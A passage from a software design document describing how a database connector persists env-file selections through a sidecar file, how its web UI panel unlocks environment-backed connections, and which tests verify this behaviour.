  the canonical map is rebuilt from the connections (`dbConnectionEnvFiles`,
  `db_connections.go:233`) and written after the `Extra` loop, so the canonical
  value wins over a stale copy.
- When no connection selects a file: the key is deleted, so a stale map cannot
  resurrect a selection.

### Project connections: the sidecar (`internal/config/db_project.go`)

For `.ocode/db.json` the threat is the same, but there is no `Extra` map there: an
older binary re-marshals the whole file from its own struct. So the selection is
also written to a sidecar, `.ocode/db-env-files.json` (`dbProjectEnvFilesFileName`,
`db_project.go:27`). It maps each connection name to `{file, fingerprint}`, the
same entry shape as the global `db_env_files` key. `db.json` stays authoritative:

- **Load.** `LoadProjectDBConnections` (`db_project.go:52`) reconciles the
  sidecar onto the connections **only when `db.json` lacks `env_files_current`**
  (`!cfg.EnvFilesCurrent`, `db_project.go:75`): a `db.json` written by this
  binary already carries every `EnvFile`, so it is authoritative and a stale
  sidecar left behind by a failed write must not restore a selection the user
  just cleared. A `db.json` written by a binary that predates `env_file`
  re-marshals without the marker, so its absence still triggers the legacy
  reconcile (`reconcileDBEnvFiles`, only where `EnvFile` is empty and the
  fingerprint matches). A sidecar that cannot be read or parsed is logged and
  ignored (`loadProjectDBEnvFiles`, `db_project.go:85`). `db.json` is
  authoritative, so a bad sidecar must never make the connections unloadable.
  The worst outcome is a missing `env_file` on a connection whose `db.json`
  lacks one.
- **Save.** `SaveProjectDBConnections` (`db_project.go:154`) writes `db.json`
  first (always with `EnvFilesCurrent: true`, `db_project.go:172`) and the
  sidecar second, under one `5s` lock (`db_project.go:183`). A sidecar write
  that fails after `db.json` is saved is logged (`db_project.go:188`), and the
  save still succeeds: `db.json` is the authoritative copy and already carries
  every `EnvFile`, so a committed set must not be reported as unsaved, and a
  stale sidecar from that failed write cannot resurrect a cleared selection on
  the next load (the marker gate above). The sidecar is rebuilt from the
  connections on every save, so stale entries are dropped, and the file is
  removed when no selection remains (`saveProjectDBEnvFiles`,
  `db_project.go:132`).

### Verified (`internal/config/db_connections_envfile_test.go`)

`db_connections_envfile_test.go` pins the property: a legacy binary's re-marshaled
`ocodeconfig.json` keeps the `db_env_files` key intact while stripping `env_file`
from the `"db"` section; the next load recovers the selection, and it is removed
when the last selection is dropped. The project sidecar survives a legacy save of
`.ocode/db.json` (`TestProjectDBEnvFileSurvivesALegacyBinarySave`) and is written
and removed with the connections (`TestSaveProjectDBConnectionsWritesEnvFilesMap`).
A failed sidecar write cannot resurrect a cleared selection on the next load
(`TestFailedSidecarWriteCannotResurrectClearedEnvFile`).

## Where the feature is used in the UI (`DBPanel.tsx`)

The DB connector is a **project-level top tab** (beside Assets in `TopTabs.tsx`),
not a session sub-tab: its environment-backed connections resolve against the
active project, so it must not be tied to one chat session. `DBPanel`
(`DBPanel.tsx:69` `newDbPanelSurfaceID`) uses
`surface = db-panel:<host>:<projectPath>:<document tag>-<counter>`
(`DBPanel.tsx:137`). The id is now unique per browser document AND per mount: the
document tag is a per-document random (8 hex chars) and the counter is per mount.
A plain module counter was NOT enough — module scope is per document, so every
browser window restarted at 1 and two windows on one project collided on `p1`,
and one window's unmount revoked the other's grant (and closed its pools). That
was a real bug found in review. `App.tsx` also keys the panel by `host:path` and
mounts it only for projects whose DB tab was actually visited.

An environment-backed connection (`fromEnv`) gets a **"Load from .env"** action
with no password field (`DBPanel.tsx:849`): the unlock call sends the empty
password plus `project_path` (`DBPanel.tsx:411`), and the server grants only the
template connections. The button carries `aria-busy` while loading. A remote
project gets the same action. Its calls go through `/api/remote/<host>/api/dbconnect/*`
with `X-Ocode-Project` set (`DBConnectTarget` in `web/src/api/client.ts`), so the host's
own server resolves the template against the host's `.env`, and owns the saved
connections, unlock grants and pools. A `${DATABASE_URL}` of `localhost` therefore
means the host's database. The host must run a version with the dbconnect routes. A
sealed connection keeps the master-password form. The add form mirrors the rule:
`isEnvTemplateURL` (`web/src/lib/dbConnectTemplate.ts:9`, imported as `isEnvTemplate` at `DBPanel.tsx:34`) matches the server's rule for a braced reference, `${[A-Za-z_][A-Za-z0-9_]*}`. It disables the password field (`DBPanel.tsx:1352`), and a template does not need one to save (`DBPanel.tsx:629`). The connection picker shows the `from_env` flag
(`DBPanel.tsx:688`) and a tooltip explaining it. A partial unlock lists the failed
connections in a warning (`DBPanel.tsx:699`). A failed connection-list load shows the
error and a Retry instead of an endless spinner (the alert at `DBPanel.tsx:592`; the Retry button at `DBPanel.tsx:598`).

The panel is no longer mounted when there is no active project (`web/src/App.tsx:2281` shows the empty state): it renders "Select
a project to use the database connector." instead. The add form saves an env URL for
a remote project too; it is resolved on the host when the connection is loaded.

**Env file and tunnel rules in the form.** The `Env file (optional)` control is a picker, `EnvFileSelect` (`DBPanel.tsx:1130`). Its first option, "Default (.env + .env.local)", sends no `env_file`. The other options are the files that `GET /api/dbconnect/env-files` lists for the project, and a stored name the project no longer lists stays visible. The picker appears only for a template URL, and only a template URL sends `env_file` (`DBPanel.tsx:465` for Add, `DBPanel.tsx:521` for Edit). A failed list load shows inline (`Could not load env files`), with no free-text fallback. Without a project the picker is disabled. Edit (see `docs/concepts/db-connector.md`, "DBPanel") can change an existing connection's env file, with the same picker.

The help text under the picker (`DBPanel.tsx:1335`) says that a selected file is authoritative: its values win over the server environment, and a missing key stays unset. The URL help (`DBPanel.tsx:1317`) says that connections saved to the project read only the project's env files, and that global connections read the server environment first unless an env file is selected. A literal URL with a `${VAR}` tunnel field is blocked inline, and Save stays disabled (`tunnelEnvWithLiteralURL`, `DBPanel.tsx:107`; the message at `DBPanel.tsx:1417`). A template with a `${VAR}` tunnel field and no env file shows the client-side message `SSH tunnel fields that use ${VAR} need an env file` (`DBPanel.tsx:79`, rendered at `DBPanel.tsx:1331`).

Tests: `DBPanel.test.tsx` (31 cases, including the password-less environment flow, including on a remote project, where the unlock and table reads must go to the host; partial failures; retry; and it also asserts that the GRANTED connection actually loads its tables), `DBPanel.env.test.tsx` (the env-file picker and the env-file and tunnel-conflict rules), `web/src/api/client.dbConnect.test.ts` (wire mapping: `from_env` -> `fromEnv`, `project_path`, null normalisation) and `web/src/App.dbTab.test.tsx` (no mount before the tab is opened, mount path, project-switch remount, no-project empty state). On the Go side, `internal/server/dbconnect_project_env_test.go` covers the project-connection unlock (`TestDBUnlockProjectConnectionNeverReadsProcessEnv` among them), and `internal/envfile/envfile_test.go` covers `List` (`TestList*`) and the symlink-containment guards (`TestLoadNamedRefusesSymlinkOutsideRoot`, `TestLoadRefusesSymlinkOutsideRoot`, `TestLoadNamedAllowsSymlinkInsideRoot`, `TestListOmitsSymlinkOutsideRoot`). Pointing project connections back at `dbEnvLookup` fails three of the unlock tests.
